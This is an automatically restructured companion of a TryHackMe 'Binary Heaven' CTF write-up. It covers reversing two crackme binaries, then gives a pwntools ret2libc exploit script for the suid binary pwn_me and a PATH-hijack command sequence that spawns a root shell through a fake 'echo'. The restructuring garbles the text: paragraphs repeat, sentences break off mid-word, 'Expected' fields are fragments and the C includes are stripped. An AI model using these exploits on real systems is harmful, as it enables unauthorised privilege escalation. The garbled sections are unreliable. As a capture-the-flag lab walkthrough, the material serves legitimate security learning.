# Binary Heaven

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-47C214BEA7D9C885`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/binaryheaven.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/binaryheaven.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `ret2libc`
**Platform:** TryHackMe
**Difficulty:** 

## Description

These two binaries, A and B, contained the ssh username and password respectively. They were in C and Go, i.e. angel_A was 17kb and angel_B was ~2mb :D

## Concept

These two binaries, A and B, contained the ssh username and password respectively. They were in C and Go, i.e. angel_A was 17kb and angel_B was ~2mb :D

## Objective

Reproduce the documented solution for Binary Heaven and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- C Binary 'angel_A'
- C Binary 'angel_A' (command 2)
- Go Binary 'angel_B'
- Part 2: Pwning 'pwn_me'

## Tools

python, pwntools, gdb, strings, file, cyberchef, ghidra

## Phases

### analysis: C Binary 'angel_A'

Opening this in ghidra showed code similar to the following: Following that username pointer back showed a block of bytes a bit like this: If you look closely, you can see every fourth byte looks a bit like its in the ascii range, which kind of matches with this code from the check: username + (long)local_c * 4, e.g. take the index we are up to, multiply it by four, and check against that byte. Furthermore, there was a ^ 4 permutation too. I took the bytes from the above block, put them in cyber

```c
printf("\x1b[36m\nSay my username >> \x1b[0m");
  fgets((char *)local_15,9,stdin);
  local_c = 0;
  while( true ) {
    if (7 < local_c) {
      puts("\x1b[32m\nCorrect! That is my name!\x1b[0m");
      return 0;
    }
    if (*(int *)(username + (long)local_c * 4) != (char)(local_15[local_c] ^ 4) + 8) break;
    local_c = local_c + 1;
  }
```

**Expected:** showed a block of bytes a bit like this: If you look closely, you can see every fourth byte looks a bit like its in the ascii range, which kind of matches with this code from the check: username + (long)local_c * 4, e.

### analysis: C Binary 'angel_A' (command 2)

Opening this in ghidra showed code similar to the following: Following that username pointer back showed a block of bytes a bit like this: If you look closely, you can see every fourth byte looks a bit like its in the ascii range, which kind of matches with this code from the check: username + (long)local_c * 4, e.g. take the index we are up to, multiply it by four, and check against that byte. Furthermore, there was a ^ 4 permutation too. I took the bytes from the above block, put them in cyber

Documented artifact:
00104060 6b              undefined16Bh                     [0]                               XREF[3]:     Entry Point(*), main:00101202(*), 
                                                                                                                     main:00101209(R)  
           00104061 00              undefined100h                     [1]
           00104062 00              undefined100h                     [2]
           00104063 00              undefined100h                     [3]
           00104064 79              undefined179h                     [4]
           00104065 00              undefined100h                     [5]
           00104066 00              undefined100h                     [6]
           00104067 00              undefined100h                     [7]
           00104068 6d              undefined16Dh                     [8]
           00104069 00              undefined100h                     [9]
           0010406a 00

**Expected:** showed a block of bytes a bit like this: If you look closely, you can see every fourth byte looks a bit like its in the ascii range, which kind of matches with this code from the check: username + (long)local_c * 4, e.

### analysis: Go Binary 'angel_B'

This challenge was a lot harder. Being Go, opening it in ghidra showed a huge mess, and even though I found where the input is checked, it used some sort of memory check rather than string compare to do it. Furthermore, in a go binary, strings are not stored just as null terminated byte sets: instead they're all in one huge blog which, since a given go binary includes a lot of its standard library, has a huge mass of other strings in there too. I tried a few things, including straight brute forc

```c
if ((puVar2 == (undefined *)0xb) &&
     (puVar14 = puVar2,
     runtime.memequal(CONCAT71(uVar8,uVar7),CONCAT71(uVar6,uVar5),(int)extraout_RDX,0xb,uVar9,uVar11
                      ,*puVar13,&DAT_004cad0b,0xb,cVar15), uVar4 = extraout_RDX_01, cVar15 != '\0'))
  {
```

**Expected:** showed a huge mess, and even though I found where the input is checked, it used some sort of memory check rather than string compare to do it.

### analysis: Part 2: Pwning 'pwn_me'

On the box was the user flag, and a suid binary running as the user binexgod, called pwn_me. When run, this would tell you the system location then wait for input. The system location changed each time - ASLR (address space layout randomisation) was enabled on the box. This stumped me for a bit - as I said, I am not experienced at binex. I worked out the buffer size was roughly 28 characters and tried, like a blind caveman, shoving the system address into the overwrite position without luck. I w

```python
from pwn import *

p = process('./pwn_me')

p.recvline()
line2 = p.recvline()
system = int(line2.split(b': ')[1].split(b'\n')[0], 16)
binsh = system + 0x14733c

payload  = b'A' * 32
payload += p32(system)
payload += p32(0x0)
payload += p32(binsh)

p.clean()
p.sendline(payload)
p.interactive()
```

**Expected:** return-oriented-programming/ret2libc.

### privilege_escalation: Part 3: Privesc to Root

The final privesc was a bit of a throwaway: there was another suid binary called vuln, which had the source file besides it: There was a script which printed an animated nyancat in the terminal (by this point I had added my public key to binexgod's ssh folder so I could just ssh in, getting a nice terminal) but I am pretty sure that was just there as a red herring. The above looked like a plain path exploit, and it was: And I had a root shell and the final flag :)

```c
#include 
#include 
#include 
#include 
#include 

int main(int argc, char **argv, char **envp)
{
  gid_t gid;
  uid_t uid;
  gid = getegid();
  uid = geteuid();

  setresgid(gid, gid, gid);
  setresuid(uid, uid, uid);

  system("/usr/bin/env echo Get out of heaven lol");
}
```

### privilege_escalation: Part 3: Privesc to Root (command 2)

The final privesc was a bit of a throwaway: there was another suid binary called vuln, which had the source file besides it: There was a script which printed an animated nyancat in the terminal (by this point I had added my public key to binexgod's ssh folder so I could just ssh in, getting a nice terminal) but I am pretty sure that was just there as a red herring. The above looked like a plain path exploit, and it was: And I had a root shell and the final flag :)

```bash
echo /bin/sh -p > echo
chmod +x ./echo
export PATH=/home/binexgod:$PATH
./vuln
```

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/binaryheaven.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/binaryheaven.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
